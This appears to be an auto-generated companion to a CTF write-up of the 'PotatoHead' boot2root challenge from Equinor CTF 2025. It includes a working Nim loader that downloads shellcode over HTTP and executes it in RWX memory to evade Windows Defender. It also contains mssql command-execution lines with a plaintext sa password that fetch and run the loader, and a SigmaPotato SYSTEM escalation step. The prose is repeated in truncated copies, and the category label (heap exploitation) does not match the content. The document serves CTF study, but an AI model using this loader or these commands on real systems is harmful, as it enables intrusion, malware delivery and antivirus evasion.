# PotatoHead (root)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7884359BB22B3DBF`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/boot2root/PotatoHead (root)/RumbleInTheJungle/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/PotatoHead%20(root)/RumbleInTheJungle/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

1. Upload loader/agent to machine using mssql 2. Abuse SeImpersonatePrivilege using a potato to spawn a new process as SYSTEM 3. Read the flag

## Concept

1. Upload loader/agent to machine using mssql 2. Abuse SeImpersonatePrivilege using a potato to spawn a new process as SYSTEM 3. Read the flag

## Objective

Reproduce the documented solution for PotatoHead (root) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bypassing defender
- Bypassing defender (command 2)
- Bypassing defender (command 3)
- Privilege escalation

## Tools

curl, python, file, crackmapexec

## Phases

### exploitation: Bypassing defender

Getting a better shell on the box was not as simple as simply requesting a reverse shell with PowerShell or uploading an agent. This was due to Windows Defender actively blocking and removing files it deemed suspicious. I wanted to use a C2 framework with an open-source agent to further explore the machine. However, Defender did not like this. To bypass this issue, one possible solution is to split the agent's execution into two stages. The first stage, a loader, fetches the agent from a differe

```nim
import winim
import winim/lean
import httpclient
func toByteSeq*(str: string): seq[byte] {.inline.} =
    @(str.toOpenArrayByte(0, str.high))
proc DownloadExecute(url:string):void=
    var client = newHttpClient()
    var response: string = client.getContent(url)
    
    var shellcode: seq[byte] = toByteSeq(response)
    let tProcess = GetCurrentProcessId()
    var pHandle: HANDLE = OpenProcess(PROCESS_ALL_ACCESS, FALSE, tProcess)
    
    let rPtr = VirtualAllocEx(pHandle,NULL,cast[SIZE_T](len(shellcode)),0x3000,PAGE_EXECUTE_READ_WRITE)
defer: CloseHandle(pHandle)
    copyMem(rPtr, addr shellcode[0], len(shellcode))
    let f = cast[proc(){.nimcall.}](rPtr)
    f()
when defined(windows):
    when isMainModule:
        DownloadExecute("http://{target_ip}:8000/b")
```

### exploitation: Bypassing defender (command 2)

Getting a better shell on the box was not as simple as simply requesting a reverse shell with PowerShell or uploading an agent. This was due to Windows Defender actively blocking and removing files it deemed suspicious. I wanted to use a C2 framework with an open-source agent to further explore the machine. However, Defender did not like this. To bypass this issue, one possible solution is to split the agent's execution into two stages. The first stage, a loader, fetches the agent from a differe

```bash
└─$ nim c -d:mingw -d:danger -d:strip --opt:size "loader.nim"
```

### exploitation: Bypassing defender (command 3)

Getting a better shell on the box was not as simple as simply requesting a reverse shell with PowerShell or uploading an agent. This was due to Windows Defender actively blocking and removing files it deemed suspicious. I wanted to use a C2 framework with an open-source agent to further explore the machine. However, Defender did not like this. To bypass this issue, one possible solution is to split the agent's execution into two stages. The first stage, a loader, fetches the agent from a differe

```bash
└─$ python3 -m http.server
└─$ nxc mssql {target_ip} -u sa -p RLFXT0PpAtk2IAyB1xKnuaFaqDX --local-auth -x 'curl http://{target_ip}:8000/a -o %TEMP%\a.exe'
└─$ nxc mssql {target_ip} -u sa -p RLFXT0PpAtk2IAyB1xKnuaFaqDX --local-auth -x '%TEMP%\a.exe'
```

### privilege_escalation: Privilege escalation

Historically, if you have the SeImpersonatePrivilege as a user on Windows you will be able to elevate your privileges to SYSTEM, as evidenced by the numerous "potato" implementations. Fortunately, we have this privilege in our current user context, which should allow us to abuse the some of these vulnerabilities. A newer "potato" option for this exploit is SigmaPotato, an extension of GodPotato. This tool leverages vulnerabilities in the rpcss service, which runs as the SYSTEM user. Additional d

Documented artifact:
$ whoami /priv

PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled

**Expected:** [+] Starting Pipe Server...
[+] Created Pipe Name: \\.\pipe\SigmaPotato\pipe\epmapper
[+] Pipe Connected!
[+] Impersonated Client: NT AUTHORITY\NETWORK SERVICE
[+] Searching for System Token...
[+] PID: 936 | Token: <REDACTED_SECRET> | User: NT AUTHORITY\SYSTEM
[+] Found System Token: True
[+] Duplicating Token...
[+] New Token Handle: 4904
[+] Current Command Length: 21 characters
[+] Creating Process via 'CreateProcessAsUserW'
[+] Process Started with PID: 5936

### privilege_escalation: Privilege escalation (command 2)

Historically, if you have the SeImpersonatePrivilege as a user on Windows you will be able to elevate your privileges to SYSTEM, as evidenced by the numerous "potato" implementations. Fortunately, we have this privilege in our current user context, which should allow us to abuse the some of these vulnerabilities. A newer "potato" option for this exploit is SigmaPotato, an extension of GodPotato. This tool leverages vulnerabilities in the rpcss service, which runs as the SYSTEM user. Additional d

Documented artifact:
inline_assembly {"assembly_name":"SigmaPotato.exe","assembly_arguments":""%TEMP%\a.exe""}

**Expected:** [+] Starting Pipe Server...
[+] Created Pipe Name: \\.\pipe\SigmaPotato\pipe\epmapper
[+] Pipe Connected!
[+] Impersonated Client: NT AUTHORITY\NETWORK SERVICE
[+] Searching for System Token...
[+] PID: 936 | Token: <REDACTED_SECRET> | User: NT AUTHORITY\SYSTEM
[+] Found System Token: True
[+] Duplicating Token...
[+] New Token Handle: 4904
[+] Current Command Length: 21 characters
[+] Creating Process via 'CreateProcessAsUserW'
[+] Process Started with PID: 5936

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/boot2root/PotatoHead (root)/RumbleInTheJungle/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/PotatoHead%20(root)/RumbleInTheJungle/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
